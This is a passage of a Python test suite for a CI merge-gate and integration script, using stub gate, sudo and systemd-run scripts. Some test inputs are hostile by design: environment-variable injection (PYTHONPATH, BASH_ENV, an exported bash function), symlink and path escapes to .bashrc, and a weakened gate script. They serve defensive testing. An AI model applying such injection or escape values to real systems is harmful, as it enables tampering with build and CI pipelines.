    assert result.returncode == 1 and "REMOVED RUN STEP (main runs it, the candidate does not): validate.yml: after" in out, out
    for leftover in tmp.glob("merge-gate.*"):
        shutil.rmtree(leftover)
    result = run(["bash", str(gate), str(repo), removed], tmp,
                 dict(env, MERGE_GATE_BASE=fixed, MERGE_GATE_ACCEPT_REMOVED="1"), check=False)
    out = result.stdout + result.stderr
    assert result.returncode == 0 and f"base={fixed}" in out and "REMOVED RUN STEP" in out, out

    # A tool that a skipped step stands for is missing: nothing runs.
    write_files(repo, {".forgejo/workflows/validate.yml": TOY_VALIDATE.format(marks=marks, breaks="third", body="true")})
    real_python_skip = next(k for k in M.SKIPS if k[1] == "Install pinned controller Python")
    real_step = next(s for j in M.load(ROOT, "validate.yml")["jobs"].values() for s in j["steps"]
                     if s["name"] == real_python_skip[1])
    text = (repo / ".forgejo/workflows/validate.yml").read_text()
    block = yaml.safe_dump([real_step], sort_keys=False, width=1000)
    block = textwrap.indent(block, "      ")
    write_files(repo, {".forgejo/workflows/validate.yml": text.replace("      - name: Rebuild controller environment\n",
                                                                         block + "      - name: Rebuild controller environment\n")})
    commit_all(repo, env, "toy: needs the controller python")
    (marks / "order").unlink(missing_ok=True)
    result = run(["bash", str(gate), str(repo), "HEAD"], tmp, dict(env, MERGE_GATE_CONTROLLER_PYTHON="/nonexistent/python3"), check=False)
    out = result.stdout + result.stderr
    assert result.returncode == 1 and "missing tool '$MERGE_GATE_CONTROLLER_PYTHON'" in out, out
    assert not (marks / "order").exists(), "no step runs when a tool is missing"

    # Tools to verify that do not match: nothing runs.
    result = run(["bash", str(gate), str(repo), "HEAD"], tmp, dict(env, MERGE_GATE_TOOLS=str(tmp / "no-tools")), check=False)
    out = result.stdout + result.stderr
    assert result.returncode == 1 and "do not match the CI pins" in out and not (marks / "order").exists(), out
    for leftover in tmp.glob("merge-gate.*"):
        shutil.rmtree(leftover)


# ── 4. lead-integrate.sh with stubs ───────────────────────────────────────────────────────────────────────────
# The stub gate runs in the stub unit's clean environment like the real one: HOME is <tmp>/merge-gate/runs/run.X/home,
# so its controls and records live four levels up.
FAKE_GATE = """\
#!/usr/bin/env bash
# Stub gate: says which copy it is (GATE_ID), records its environment, behaves as $T/fake-gate.mode says.
set -euo pipefail
GATE_ID={gate_id}
T=$(dirname "$(dirname "$(dirname "$(dirname "$HOME")")")")
sha=$(git --git-dir="$1" rev-parse "$2^{{commit}}")
tree=$(git --git-dir="$1" rev-parse "$2^{{tree}}")
echo "merge-gate: candidate $sha tree $tree"
test -f "$(dirname "$0")/merge-gate-steps.py"
echo "$GATE_ID $(id -un) $1 $2 $(dirname "$0") $(cat "$MERGE_GATE_HARNESS/harness/MARK")" >> "$T/gate.calls"
env > "$T/gate.env"
mode=$(cat "$T/fake-gate.mode" 2>/dev/null || echo pass)
pass() {{ echo "merge-gate: PASS sha=$1 tree=$2 ran=1 skipped=0 total=1 tools=unverified base=$MERGE_GATE_BASE"; }}
w=$HOME/w
git init -q "$w"; git -C "$w" fetch -q "$1" "$2"; git -C "$w" checkout -q FETCH_HEAD
patch() {{ git -C "$w" add -A; {{ git -C "$w" diff --cached --binary; cat "$T/extra.patch" 2>/dev/null || true; }} \\
  | sed 's/^/merge-gate: maps-patch | /'; echo "merge-gate: MAPS-STALE sha=$sha tree=$tree"; exit 3; }}
index() {{ (cd "$w" && python3 -I -B -c 'import sys; sys.path.insert(0, sys.argv[1]); from harness.cli import main
sys.exit(main(["docs", "index"]))' "$MERGE_GATE_HARNESS"); }}
case $mode in
  fail) echo "merge-gate: FAIL step 3/9 validate.yml: toy (exit 1, 0s)"; exit 1 ;;
  othersha) pass 0123456789012345678901234567890123456789 "$tree" ;;
  othertree) pass "$sha" 0123456789012345678901234567890123456789 ;;
  nopass) echo "merge-gate: all good, trust me" ;;
  changed) echo "merge-gate-steps: !!! CHANGED RUN STEP (same name, other body): validate.yml: lint"; pass "$sha" "$tree" ;;
  maps) index; [ -z "$(git -C "$w" status --porcelain)" ] && pass "$sha" "$tree" || patch ;;
  maps-mode) chmod +x "$w/docs/knowledge-map.md"; patch ;;
  maps-link) ln -sfn ../../../.bashrc "$w/docs/hubs/link.md"; patch ;;
  maps-delete) rm "$w/docs/dashboard.md"; patch ;;
  maps-new) echo new > "$w/docs/hubs/new.md"; patch ;;
  maps-other) echo changed > "$w/shared.txt"; patch ;;
  maps-extra) patch ;;
  *) pass "$sha" "$tree" ;;
esac
"""
WEAK_GATE = """\
#!/usr/bin/env bash
T=$(dirname "$(dirname "$(dirname "$(dirname "$HOME")")")")
echo weakened-gate-ran >> "$T/gate.calls"
echo "merge-gate: PASS sha=$(git --git-dir="$1" rev-parse "$2^{commit}") tree=$(git --git-dir="$1" rev-parse "$2^{tree}") ran=1 skipped=0 total=1 tools=unverified base=$MERGE_GATE_BASE"
"""
SUDO_STUB = """\
#!/usr/bin/env bash
# Stub sudo: records its arguments, drops its own options, runs the rest as the current user.
echo "$*" >> "$SUDO_LOG"
while [ $# -gt 0 ]; do case "$1" in -u|-g) shift 2 ;; -*) shift ;; *) break ;; esac; done
exec "$@"
"""
SYSTEMD_RUN_STUB = """\
#!/usr/bin/env bash
# Stub systemd-run: records its argv (one per line), then runs the command as a unit would: in WorkingDirectory=,
# with nothing but the Environment= assignments (no User= switch, no sandbox).
printf '%s\\n' "$@" > "$SYSTEMD_RUN_ARGV"
envs=() wd=/
while [ $# -gt 0 ]; do
  case "$1" in
    -p) case "$2" in Environment=*) envs+=("${2#Environment=}") ;; WorkingDirectory=*) wd=${2#WorkingDirectory=} ;; esac
        shift 2 ;;
    -*) shift ;;
    *) break ;;
  esac
done
cd "$wd" && exec env -i "${envs[@]}" "$@"
"""
PGREP_STUB = """\
#!/usr/bin/env bash
# Stub pgrep: the gate account is idle unless the test says otherwise.
[ -e "$PGREP_BUSY" ] && { echo 4242; exit 0; }
exit 1
"""


def fake_gate_files(gate_id):
    """The stub gate beside the real parser: lead-integrate.sh runs main's parser itself for the patch checks."""
    return {"scripts/merge-gate.sh": FAKE_GATE.format(gate_id=gate_id), "scripts/merge-gate-steps.py": STEPS.read_text()}


def setup_integration(tmp: Path, files: dict):
    """A remote, the lead's checkout of it (hook installed), the gate tree and the stubs."""
    env = toy_env(tmp)
    stubs = tmp / "stubs"
    stubs.mkdir()
    for name, text in (("sudo", SUDO_STUB), ("pgrep", PGREP_STUB), ("systemd-run", SYSTEMD_RUN_STUB)):
        (stubs / name).write_text(text)
        (stubs / name).chmod(0o755)
    group = grp.getgrgid(os.getgid()).gr_name
    gate_root = tmp / "merge-gate"
    gate_root.mkdir()
    gate_root.chmod(0o2750)
    (tmp / "stray").mkdir()
    env.update(PATH=f"{stubs}:{env['PATH']}", SUDO_LOG=str(tmp / "sudo.log"), PGREP_BUSY=str(tmp / "pgrep.busy"),
               SYSTEMD_RUN_ARGV=str(tmp / "systemd-run.argv"), MERGE_GATE_USER=getpass.getuser(),
               MERGE_GATE_GROUP=group, MERGE_GATE_ROOT=str(gate_root), MERGE_GATE_TOOLS="none",
               MERGE_GATE_STRAY_ROOTS=str(tmp / "stray"))
    (tmp / "gate.calls").write_text("")
    origin = tmp / "origin.git"
    git(tmp, env, "init", "-q", "--bare", str(origin))
    seed = tmp / "seed"
    write_files(seed, TOY_HARNESS | files)
    (seed / ".githooks").mkdir(parents=True, exist_ok=True)
    shutil.copy(HOOK, seed / ".githooks/pre-push")
    write_files(seed, {".gitignore": ".local/\n.venv/\n", "shared.txt": "one\n", "docs/home.md": "home\n"})
    (seed / "docs/hubs").mkdir(parents=True, exist_ok=True)
    (seed / "docs/hubs/link.md").symlink_to("../home.md")
    git(seed, env, "init", "-q")
    commit_all(seed, env, "toy: base")
    git(seed, env, "push", "-q", str(origin), "main")
    lead = tmp / "lead"
    git(tmp, env, "clone", "-q", str(origin), str(lead))
    run(["bash", str(INSTALL_HOOKS)], lead, env)
    return env, origin, lead


def worker_branch(lead, env, name, files, base="origin/main", remove=()):
    git(lead, env, "checkout", "-q", "-b", name, base)
    write_files(lead, files)
    for path in remove:
        git(lead, env, "rm", "-q", "-r", path)
    sha = commit_all(lead, env, f"feat: {name}")
    git(lead, env, "checkout", "-q", "main")
    return sha


def gate_calls(tmp):
    """[(gate id, user, git dir, ref, code dir, harness mark)] of the stub gates, in order."""
    return [tuple(line.split()) for line in (tmp / "gate.calls").read_text().splitlines()]


def integrate(lead, env, *args):
    result = run(["bash", str(INTEGRATE), *args], lead, env, check=False)
    return result.returncode, result.stdout + result.stderr


def drop_worktrees(lead, env):
    for line in git(lead, env, "worktree", "list", "--porcelain").splitlines()[1:]:
        if line.startswith("worktree "):
            git(lead, env, "worktree", "remove", "--force", line.split(" ", 1)[1])


def drop_runs(tmp):
    for kept in (tmp / "merge-gate/runs").iterdir():
        shutil.rmtree(kept)


def expected_unit_argv(env, run_dir, code_dir, base, sha, accept_removed="0"):
    """The exact systemd-run command line lead-integrate.sh must use (what sudo -n is given)."""
    user, group = env["MERGE_GATE_USER"], env["MERGE_GATE_GROUP"]
    return ["--wait", "--pipe", "--collect", "--quiet", "--expand-environment=no", None,  # --unit=<varies>
            "-p", f"User={user}", "-p", f"Group={group}",
            "-p", "PrivateTmp=yes", "-p", "PrivateDevices=yes", "-p", "NoNewPrivileges=yes", "-p", "RestrictSUIDSGID=yes",
            "-p", "RemoveIPC=yes", "-p", "ProtectSystem=strict", "-p", "ProtectHome=yes", "-p", f"ReadWritePaths={run_dir}",
            "-p", "KillMode=control-group", "-p", "RuntimeMaxSec=2h", "-p", "MemoryMax=8G", "-p", "TasksMax=4096",
            "-p", "UMask=0027", "-p", f"WorkingDirectory={run_dir}",
            "-p", "Environment=PATH=/usr/bin:/bin", "-p", f"Environment=HOME={run_dir}/home", "-p", "Environment=LANG=C.UTF-8",
            "-p", f"Environment=TMPDIR={run_dir}", "-p", f"Environment=MERGE_GATE_TMPDIR={run_dir}",
            "-p", f"Environment=MERGE_GATE_PYTHON={env['MERGE_GATE_PYTHON']}",
            "-p", f"Environment=MERGE_GATE_TOOLS={env['MERGE_GATE_TOOLS']}",
            "-p", f"Environment=MERGE_GATE_HARNESS={code_dir}/agent-harness", "-p", f"Environment=MERGE_GATE_BASE={base}",
            "-p", f"Environment=MERGE_GATE_ACCEPT_REMOVED={accept_removed}", "-p", "Environment=MERGE_GATE_TAIL=40",
            "/bin/bash", "--noprofile", "--norc", f"{code_dir}/merge-gate.sh",
            str(Path(env["MERGE_GATE_ROOT"]) / "candidates.git"), sha]


def check_unit_argv(tmp, env, base, accept_removed="0"):
    argv = (tmp / "systemd-run.argv").read_text().splitlines()
    run_dir = next(a.split("=", 1)[1] for a in argv if a.startswith("ReadWritePaths="))
    code_dir = str(Path(argv[-3]).parent)
    assert Path(run_dir).parent == tmp / "merge-gate/runs" and Path(code_dir).parent == tmp / "merge-gate", argv
    expected = expected_unit_argv(env, run_dir, code_dir, base, argv[-1], accept_removed)
    assert argv[5].startswith("--unit=merge-gate-") and argv[:5] + argv[6:] == expected[:5] + expected[6:], \
        "\n".join(f"{a!r} != {b!r}" for a, b in zip(argv, expected) if a != b) or (argv, expected)
    sudo = (tmp / "sudo.log").read_text().splitlines()
    assert any(line.startswith("-n systemd-run --wait --pipe --collect ") for line in sudo), sudo
    assert not any("pkill" in line for line in sudo), "the unit's cgroup is killed, never pkill"
    return run_dir


def check_integration(tmp: Path):
    env, origin, lead = setup_integration(tmp, fake_gate_files("main"))
    stamps = lead / ".local/merge-gate"
    runs = tmp / "merge-gate/runs"
    start = git(lead, env, "rev-parse", "main")
    mode = tmp / "fake-gate.mode"

    def origin_main():
        return git(lead, env, "--git-dir", str(origin), "rev-parse", "main")

    def nothing_moved(rc, out, needle):
        assert rc != 0 and needle in out, out
        assert git(lead, env, "rev-parse", "main") == before == origin_main(), out
        drop_worktrees(lead, env)

    worker_branch(lead, env, "task/one", {"feature-1.txt": "one\n"})
    before = start

    # The gate fails: no stamp, main and origin unchanged, the worktree and the run directory kept.
    mode.write_text("fail")
    rc, out = integrate(lead, env, "task/one")
    assert rc != 0 and "the main merge gate failed" in out and "worktree kept" in out, out
    assert git(lead, env, "rev-parse", "main") == start and origin_main() == start
    assert not list(stamps.glob("*.ok")), "no stamp without a pass"
    run_dir = check_unit_argv(tmp, env, start)
    sudo = (tmp / "sudo.log").read_text().splitlines()
    assert f"-n install -d -o {env['MERGE_GATE_USER']} -g {env['MERGE_GATE_GROUP']} -m 0750 -- {run_dir}" in sudo, sudo
    finds = [line for line in sudo if line.startswith(f"-n find {tmp / 'stray'} -mindepth 1 -xdev ( -path {runs} -prune ) -o -user ")]
    assert len(finds) == 2, "the account's files are searched for before and after the run"
    calls = gate_calls(tmp)
    assert len(calls) == 1 and calls[0][0] == "main" and calls[0][2] == str(tmp / "merge-gate/candidates.git"), calls
    assert calls[0][5] == "main", "main's harness is shipped with the gate"
    assert not [p for p in (tmp / "merge-gate").iterdir() if p.name.startswith("code.")], "copies are removed"
    assert [str(p) for p in runs.iterdir()] == [run_dir] and f"kept for inspection (14 days): {run_dir}" in out, out
    drop_runs(tmp)
    drop_worktrees(lead, env)

    # The unit's environment is exactly its Environment= list: nothing of the caller's reaches the gate.
    hostile = dict(env, PYTHONPATH=str(tmp / "evil"), BASH_ENV=str(tmp / "evil.sh"), LD_PRELOAD="",
                   **{"BASH_FUNC_bash%%": "() { echo hijacked; }"})
    integrate(lead, hostile, "task/one")
    gate_env = dict(line.split("=", 1) for line in (tmp / "gate.env").read_text().splitlines() if "=" in line)
    assert set(gate_env) - {"PWD", "SHLVL", "_", "OLDPWD"} == {
        "PATH", "HOME", "LANG", "TMPDIR", "MERGE_GATE_TMPDIR", "MERGE_GATE_PYTHON", "MERGE_GATE_TOOLS",
        "MERGE_GATE_HARNESS", "MERGE_GATE_BASE", "MERGE_GATE_ACCEPT_REMOVED", "MERGE_GATE_TAIL"}, gate_env
    assert gate_env["PATH"] == "/usr/bin:/bin" and gate_env["HOME"].startswith(str(runs)), gate_env
    drop_runs(tmp)
    drop_worktrees(lead, env)

    # Exit 0 is not enough: the PASS line must name the candidate's sha and tree.
    for bogus in ("othersha", "othertree", "nopass"):
        mode.write_text(bogus)
        rc, out = integrate(lead, env, "task/one")
        nothing_moved(rc, out, "exited 0 without a PASS line naming")
    assert not list(stamps.glob("*.ok"))

    # Something still runs as the gate account, or it left a file anywhere: refused before any gate.
    calls_before = len(gate_calls(tmp))
    (tmp / "pgrep.busy").write_text("")
    rc, out = integrate(lead, env, "task/one")
    nothing_moved(rc, out, "are running")
    (tmp / "pgrep.busy").unlink()
    (tmp / "stray/shm-leftover").write_text("setuid shell, say\n")
    rc, out = integrate(lead, env, "task/one")
    nothing_moved(rc, out, f"files of {env['MERGE_GATE_USER']} exist outside {runs}")
    assert f"  {tmp / 'stray/shm-leftover'}" in out, out
    (tmp / "stray/shm-leftover").unlink()
    assert len(gate_calls(tmp)) == calls_before

    # The gate tree must be the lead's, 2750, and not a link; so must every entry of the code copy.
    (tmp / "merge-gate").chmod(0o2770)
    rc, out = integrate(lead, env, "task/one")
    assert rc != 0 and "expected" in out and "refusing to run the gate" in out, out
    (tmp / "merge-gate").chmod(0o2750)
    runs.chmod(0o2770)
    rc, out = integrate(lead, env, "task/one")
    nothing_moved(rc, out, f"{runs} is ")
    runs.chmod(0o2750)
    link = tmp / "merge-gate-link"
    link.symlink_to(tmp / "merge-gate")
    rc, out = integrate(lead, dict(env, MERGE_GATE_ROOT=str(link)), "task/one")
    assert rc != 0 and "symbolic link" in out, out
    drop_worktrees(lead, env)

    # Old failed runs and gate refs go after 14 days; recent ones stay.
    old_run, new_run = runs / "run.old", runs / "run.recent"
    old_run.mkdir()
    new_run.mkdir()
    os.utime(old_run, (0, 0))
    cand = tmp / "merge-gate/candidates.git"
    old_env = dict(env, GIT_COMMITTER_DATE="2000-01-01T00:00:00Z", GIT_AUTHOR_DATE="2000-01-01T00:00:00Z")
    git(lead, old_env, "checkout", "-q", "-b", "old-candidate", "origin/main")
    git(lead, old_env, "commit", "-q", "--allow-empty", "-m", "old")
    git(lead, env, "push", "-q", "--no-verify", str(cand), "old-candidate:refs/heads/gate/old")
    git(lead, env, "checkout", "-q", "main")

    # The gate passes, --no-push: stamp, fast-forward to a --no-ff merge, no push.
    mode.write_text("changed")
    rc, out = integrate(lead, env, "task/one", "--message", "merge: task one", "--no-push")
    assert rc == 0, out
    assert not old_run.exists() and new_run.exists() and f"removed the old run {old_run}" in out, out
    assert "refs/heads/gate/old" not in git(lead, env, "--git-dir", str(cand), "for-each-ref")
    new_run.rmdir()
    assert "GATE ITSELF CHANGED" not in out and "WARNING" not in out, out
    assert "!!! this candidate changes the body of these CI steps" in out and "  !!! validate.yml: lint" in out, out
    sha = git(lead, env, "rev-parse", "main")
    tree = git(lead, env, "rev-parse", "main^{tree}")
    assert len(git(lead, env, "rev-list", "--parents", "-n1", "main").split()) == 3, "a merge commit (--no-ff)"
    assert git(lead, env, "log", "-1", "--format=%s", "main") == "merge: task one"
    assert origin_main() == start, "--no-push pushes nothing"
    stamp = (stamps / f"{sha}.ok").read_text().splitlines()
    assert f"sha={sha}" in stamp and f"tree={tree}" in stamp, stamp
    assert any(line.startswith(f"summary=merge-gate: PASS sha={sha} tree={tree}") for line in stamp), stamp
    assert "changed_step=validate.yml: lint" in stamp and "tools=unverified (MERGE_GATE_TOOLS=none)" in stamp, stamp
    assert not list(runs.iterdir()), "the run directory of a pass is removed"
    assert git(lead, env, "worktree", "list", "--porcelain").count("worktree ") == 1, "the worktree is removed"
    assert f"refs/heads/gate/{sha}" not in git(lead, env, "--git-dir", str(cand), "for-each-ref"), "its gate ref is removed"
    git(lead, env, "push", "-q", "origin", "main")  # the stamp lets the lead push later through the hook
    before = origin_main()
    assert before == sha

    # --accept-removed-steps reaches the gate.
    worker_branch(lead, env, "task/removed", {"feature-9.txt": "nine\n"})
    mode.write_text("fail")
    integrate(lead, env, "task/removed", "--accept-removed-steps")
    check_unit_argv(tmp, env, before, accept_removed="1")
    drop_runs(tmp)
    drop_worktrees(lead, env)

    # Stale generated docs: main's harness indexes in the gate; the patch is applied, committed, gated again.
    worker_branch(lead, env, "task/maps", {"feature-2.txt": "two\n",
                                           "tools/agent-harness/harness/MARK": "candidate\n"})
    mode.write_text("maps")
    calls_before = len(gate_calls(tmp))
    rc, out = integrate(lead, env, "task/maps")
    assert rc == 0 and "(attempt 2)" in out, out
    assert {c[5] for c in gate_calls(tmp)[calls_before:]} == {"main"}, "main's harness, not the candidate's"
    merged = origin_main()
    assert git(lead, env, "show", f"{merged}:docs/knowledge-map.md").split() == ["feature-0.txt", "feature-1.txt",
                                                                                    "feature-2.txt"]
    assert len(git(lead, env, "rev-list", "--parents", "-n1", merged).split()) == 3, "still one merge commit"
    assert re.search(r"^ +docs/knowledge-map.md \| +\d+ \++$", out, re.M), out
    assert any(re.fullmatch(r"maps_patch=docs/knowledge-map.md \| +\d+ \++", line) for line in
               (stamps / f"{merged}.ok").read_text().splitlines()), "and recorded in the stamp"
    assert list(stamps.glob("*.maps.patch")), "the applied patch is kept"
    before = merged
    # Anything but a plain modification of a generated file, or the creation of a generated name, is refused.
    rename = "diff --git a/docs/home.md b/docs/km.md\nsimilarity index 100%\nrename from docs/home.md\nrename to docs/km.md\n"
    for kind, needle in (("maps-mode", "not a plain text modification"), ("maps-link", "120000"),
                         ("maps-delete", "not a plain text modification"), ("maps-new", "outside the generated names"),
                         ("maps-other", "shared.txt: not a generated file"), ("maps-extra", "unusable header")):
        worker_branch(lead, env, f"task/{kind}", {f"feature-{kind}.txt": "x\n"})
        mode.write_text(kind)
        if kind == "maps-extra":
            (tmp / "extra.patch").write_text(rename)
        rc, out = integrate(lead, env, f"task/{kind}")
        nothing_moved(rc, out, needle)
        assert "the generated-docs patch is refused" in out, out
    (tmp / "extra.patch").unlink()
    mode.write_text("pass")

    # The candidate touches the gate: refused without --accept-gate-change.
    worker_branch(lead, env, "task/gate", {"scripts/merge-gate.sh": FAKE_GATE.format(gate_id="candidate")})
    rc, out = integrate(lead, env, "task/gate")
    nothing_moved(rc, out, "refused: the candidate touches the gate")
    assert "THE GATE ITSELF CHANGED in this candidate: scripts/merge-gate.sh" in out, out
    for touched in ({"scripts/install-hooks.sh": "#!/bin/sh\n"}, {".githooks/pre-push": "#!/bin/sh\nexit 0\n"},
                    {"scripts/lead-integrate.sh": "#!/bin/sh\n"}, {"Makefile": "install-hooks:\n\ttrue\n"},
                    {".forgejo/workflows/deploy.yml": "on: push\njobs: {}\n"},
                    {"harness.yaml": TOY_HARNESS["harness.yaml"] + "verification: {}\n"}):
        name = "task/touch-" + re.sub(r"[^a-z]", "-", next(iter(touched)))
        worker_branch(lead, env, name, touched)
        rc, out = integrate(lead, env, name)
        nothing_moved(rc, out, "refused: the candidate touches the gate")
    # harness.yaml pointing the harness elsewhere, or gone: named, and refused.
    escape = TOY_HARNESS["harness.yaml"].replace("docs/knowledge-map.md", "../../../.bashrc")
    worker_branch(lead, env, "task/harness-escape", {"harness.yaml": escape})
    rc, out = integrate(lead, env, "task/harness-escape")
    nothing_moved(rc, out, "refused: the candidate touches the gate")
    assert "!!! the candidate's harness.yaml changes where the harness reads and writes: paths" in out, out
    worker_branch(lead, env, "task/harness-gone", {}, remove=("harness.yaml",))
    rc, out = integrate(lead, env, "task/harness-gone")
    nothing_moved(rc, out, "harness.yaml (added or removed)")
    # ... with --accept-gate-change: main's gate, then the candidate's; both pass; both summaries in the stamp.
    calls_before = len(gate_calls(tmp))
    rc, out = integrate(lead, env, "task/gate", "--accept-gate-change")
    assert rc == 0, out
    assert [c[0] for c in gate_calls(tmp)[calls_before:]] == ["main", "candidate"], gate_calls(tmp)
    merged = origin_main()
    stamp = (stamps / f"{merged}.ok").read_text()
    assert f"summary_candidate_gate=merge-gate: PASS sha={merged} " in stamp and "gate_change=scripts/merge-gate.sh" in stamp
    before = merged
    # ... and when the candidate's gate fails, nothing moves even though main's passed.
    worker_branch(lead, env, "task/gate-fails", {"scripts/merge-gate.sh": "#!/usr/bin/env bash\nexit 1\n"})
    rc, out = integrate(lead, env, "task/gate-fails", "--accept-gate-change")
    nothing_moved(rc, out, "the candidate merge gate failed")
    drop_runs(tmp)
    # ... and a candidate that deletes the gate is refused.
    worker_branch(lead, env, "task/no-gate", {}, remove=("scripts/merge-gate.sh",))
    rc, out = integrate(lead, env, "task/no-gate", "--accept-gate-change")
    nothing_moved(rc, out, "the candidate removes the merge gate")

    # A conflict stops before the gate; the worktree is left for the lead.
    worker_branch(lead, env, "task/conflict", {"shared.txt": "worker\n"})
    other = tmp / "other"
    git(tmp, env, "clone", "-q", str(origin), str(other))
    (other / "shared.txt").write_text("lead\n")
    racing = commit_all(other, env, "toy: someone else's change on main")
    git(other, env, "push", "-q", "--no-verify", "origin", "main")
    calls = (tmp / "gate.calls").read_text()
    rc, out = integrate(lead, env, "task/conflict")
    assert rc != 0 and "merge conflict" in out, out
    assert git(lead, env, "rev-parse", "main") == before and origin_main() == racing
    assert (tmp / "gate.calls").read_text() == calls, "no gate run after a conflict"
    left = [p for p in (lead / ".local/integrate").iterdir() if p.name.startswith("task-conflict-")]
    assert len(left) == 1 and (left[0] / "shared.txt").read_text().startswith("<<<<<<<"), "worktree left for the lead"


def check_integration_bootstrap(tmp: Path):
    """origin/main has no gate yet: the candidate's gate runs, with a warning, and the stamp says so."""
    env, origin, lead = setup_integration(tmp, {})
    worker_branch(lead, env, "task/introduce", fake_gate_files("introduced"))
    rc, out = integrate(lead, env, "task/introduce", "--accept-gate-change")
    assert rc == 0, out
    assert "WARNING: origin/main has no merge gate yet (bootstrap)" in out, out
    assert [c[0] for c in gate_calls(tmp)] == ["introduced"], gate_calls(tmp)
    sha = git(lead, env, "--git-dir", str(origin), "rev-parse", "main")
    assert "gate=bootstrap" in (lead / f".local/merge-gate/{sha}.ok").read_text()


def check_weakened_gate(tmp: Path):
    """The real gate on main fails a candidate whose own gate was weakened to pass at once."""
    marks = tmp / "marks"
    marks.mkdir()
    env, origin, lead = setup_integration(tmp, toy_gate_files(marks))
    # The real gate runs with PATH=/usr/bin:/bin; its plan needs an interpreter with PyYAML.
    env["MERGE_GATE_PYTHON"] = sys.executable
    start = git(lead, env, "rev-parse", "main")
    worker_branch(lead, env, "task/weaken", {
        "scripts/merge-gate.sh": WEAK_GATE,
        ".forgejo/workflows/validate.yml": TOY_VALIDATE.format(marks=marks, breaks="third", body="exit 3"),
    })
    rc, out = integrate(lead, env, "task/weaken")
    assert rc != 0 and "refused: the candidate touches the gate" in out, out
    drop_worktrees(lead, env)
    rc, out = integrate(lead, env, "task/weaken", "--accept-gate-change")
    assert rc != 0, out
    assert "THE GATE ITSELF CHANGED in this candidate: scripts/merge-gate.sh" in out, out
    assert "the main merge gate failed" in out, out
    assert "merge-gate-steps: !!! CHANGED RUN STEP (same name, other body): validate.yml: third" in out, out
    assert "merge-gate: FAIL step 5/8 validate.yml: third (exit 3" in out, out
    assert "weakened-gate-ran" not in (tmp / "gate.calls").read_text(), "the weakened gate never got to vote"
    assert git(lead, env, "rev-parse", "main") == start
    assert git(lead, env, "--git-dir", str(origin), "rev-parse", "main") == start
    assert not list((lead / ".local/merge-gate").glob("*.ok"))


def check_tool_verification(tmp: Path):
    """The real gate through lead-integrate.sh with a tool directory to verify: good passes, tampering fails."""
    marks = tmp / "marks"
    marks.mkdir()
    tools = tmp / "tools"
    table, payload = make_tool_tree(tools)
    # main's parser with this tool table and owner (the real one requires root-owned files of the CI pins).
    parser = STEPS.read_text().replace('\nif __name__ == "__main__":',
                                       f"\nTOOLS = {table!r}\nTOOL_OWNER_UID = {os.getuid()}\n\nif __name__ == \"__main__\":")
    env, origin, lead = setup_integration(tmp, toy_gate_files(marks) | {"scripts/merge-gate-steps.py": parser})
    env.update(MERGE_GATE_PYTHON=sys.executable, MERGE_GATE_TOOLS=str(tools))
    worker_branch(lead, env, "task/tools", {"feature-1.txt": "one\n", "docs/knowledge-map.md": "feature-0.txt\nfeature-1.txt\n"})
    rc, out = integrate(lead, env, "task/tools")
    assert rc == 0 and " tools=verified " in out, out
    sha = git(lead, env, "rev-parse", "main")
    assert "tools=unverified" not in (lead / f".local/merge-gate/{sha}.ok").read_text()
    for label, spoil, restore in (
            ("tampered", lambda: (tools / "bin/zipped").write_bytes(b"tampered"),
             lambda: (tools / "bin/zipped").write_bytes(payload["zipped"])),
            ("group-writable", lambda: (tools / "bin/raw").chmod(0o664), lambda: (tools / "bin/raw").chmod(0o644))):
        spoil()
        worker_branch(lead, env, f"task/tools-{label}", {f"feature-{label}.txt": "x\n"})
        rc, out = integrate(lead, env, f"task/tools-{label}")
        assert rc != 0 and "do not match the CI pins; nothing was run" in out and "the main merge gate failed" in out, (label, out)
        assert git(lead, env, "rev-parse", "main") == sha, label
        restore()
        drop_worktrees(lead, env)
        drop_runs(tmp)


# ── 5. the pre-push hook ──────────────────────────────────────────────────────────────────────────────────────
def check_hook(tmp: Path):
    env = toy_env(tmp)
    origin = tmp / "hook-origin.git"
    git(tmp, env, "init", "-q", "--bare", str(origin))
    repo = tmp / "hook"
    write_files(repo, {".gitignore": ".local/\n", "a.txt": "a\n"})
    (repo / ".githooks").mkdir()
    shutil.copy(HOOK, repo / ".githooks/pre-push")
    git(repo, env, "init", "-q")
    git(repo, env, "remote", "add", "origin", str(origin))
    first = commit_all(repo, env, "toy: a")
    git(repo, env, "push", "-q", "--no-verify", "origin", "main")
    git(repo, env, "fetch", "-q", "origin")
    hooks = repo / ".git/hooks"

    # Installed as a copy of origin/main's hook, mode 0755; a link from the first version is replaced.
    hooks.mkdir(exist_ok=True)
    (hooks / "pre-push").symlink_to(repo / ".githooks/pre-push")
    out = run(["bash", str(INSTALL_HOOKS)], repo, env).stdout
    assert "origin/main:.githooks/pre-push" in out, out
    installed = hooks / "pre-push"
    assert not installed.is_symlink() and installed.stat().st_mode & 0o777 == 0o755
    assert installed.read_text() == HOOK.read_text()
    # A later change in the working tree does not change the installed hook.
    (repo / ".githooks/pre-push").write_text("#!/bin/sh\nexit 0\n")
    assert installed.read_text() == HOOK.read_text()
    git(repo, env, "checkout", "-q", "--", ".githooks/pre-push")
    run(["bash", str(INSTALL_HOOKS)], repo, env)  # idempotent
    assert git(repo, env, "config", "--get", "core.hooksPath", check=False) == "", "pre-commit hooks keep working"
    foreign = tmp / "foreign"
    git(tmp, env, "clone", "-q", str(origin), str(foreign))
    (foreign / ".git/hooks/pre-push").write_text("#!/bin/sh\necho mine\n")
    result = run(["bash", str(INSTALL_HOOKS)], foreign, env, check=False)
    assert result.returncode != 0 and "not the merge-gate hook" in result.stderr, result.stderr

    stamps = repo / ".local/merge-gate"
    stamps.mkdir(parents=True)

    def push(*extra, bypass=None, cwd=repo):
        e = dict(env)
        if bypass is not None:
            e["MERGE_GATE_BYPASS"] = bypass
        return run(["git", "push", "origin", *extra], cwd, e, check=False)

    (repo / "b.txt").write_text("b\n")
    sha = commit_all(repo, env, "toy: b")
    tree = git(repo, env, "rev-parse", "HEAD^{tree}")
    result = push("main")
    assert result.returncode != 0 and "has no merge-gate stamp" in result.stderr, result.stderr
    assert git(repo, env, "ls-remote", "origin", "refs/heads/main").split()[0] == first
    assert push("main:refs/heads/topic").returncode == 0, "another branch is not the hook's concern"
    # A stamp for another tree: refused.
    (stamps / f"{sha}.ok").write_text(f"sha={sha}\ntree={git(repo, env, 'rev-parse', first + '^{tree}')}\n")
    result = push("main")
    assert result.returncode != 0 and "for another tree" in result.stderr, result.stderr
    # A matching stamp: accepted.
    (stamps / f"{sha}.ok").write_text(f"sha={sha}\ntree={tree}\ndate=2026-12-04T00:00:00Z\nsummary=merge-gate: PASS\n")
    result = push("main")
